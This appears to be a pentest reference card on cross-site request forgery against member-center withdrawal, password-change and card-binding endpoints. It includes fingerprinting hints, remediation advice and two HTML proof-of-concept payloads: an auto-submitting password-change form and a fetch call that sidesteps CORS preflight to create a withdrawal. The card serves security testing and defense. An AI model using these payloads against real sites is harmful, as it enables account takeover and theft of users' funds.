---
title: CSRF (Withdrawal / Password Change / Card Binding Without Token)
cve: None (implementation flaw)
severity: high
cvss: 8.0
product: In-house member center (Cookie session)
versions: Any
ports: 80, 443
keywords: csrf, cross-site, withdrawal, password change, card binding, token
entry: Critical operations lack CSRF token and SameSite is not set
verified: false
sources: Compiled from public sources (implementation flaw category)
---

## Fingerprinting

- Critical requests (withdrawal / password change / card binding) carry only the Cookie, with no `csrf`/`token` parameter;
- Response `Set-Cookie` has no `SameSite`.

## Prerequisites

- The victim is logged in to the target site; the attacker can lure them into visiting a page.

## PoC

```html
<!-- attacker page: auto-submit password change -->
<form id="f" action="https://target/api/user/updatePwd" method="POST"
      enctype="application/x-www-form-urlencoded">
  <input name="newPwd" value="Passw0rd!2026">
  <input name="uid" value="1001">
</form>
<script>document.getElementById('f').submit()</script>
```

```html
<!-- or JSON endpoint: use fetch + text/plain to bypass preflight -->
<script>
fetch('https://target/api/withdraw/apply', {
  method:'POST', credentials:'include',
  headers:{'Content-Type':'text/plain'},
  body:JSON.stringify({amount:100, bankId:9})
})
</script>
```

```bash
# Verification: log in with your own account, open the page; if the account is changed / a withdrawal order is created = hit
```

## Exploitation Steps

1. First confirm there is no token and no SameSite;
2. Test locally with your own account;
3. After a hit, assess the impact of the operation (password change / withdrawal / card binding);
4. Evidence: captured request + server-side state change.

## Remediation and Mitigation

- Add a CSRF token (one-time) to critical operations + `SameSite=Lax/Strict`; validate Origin/Referer.

## References

- OWASP CSRF protection; CWE-352.
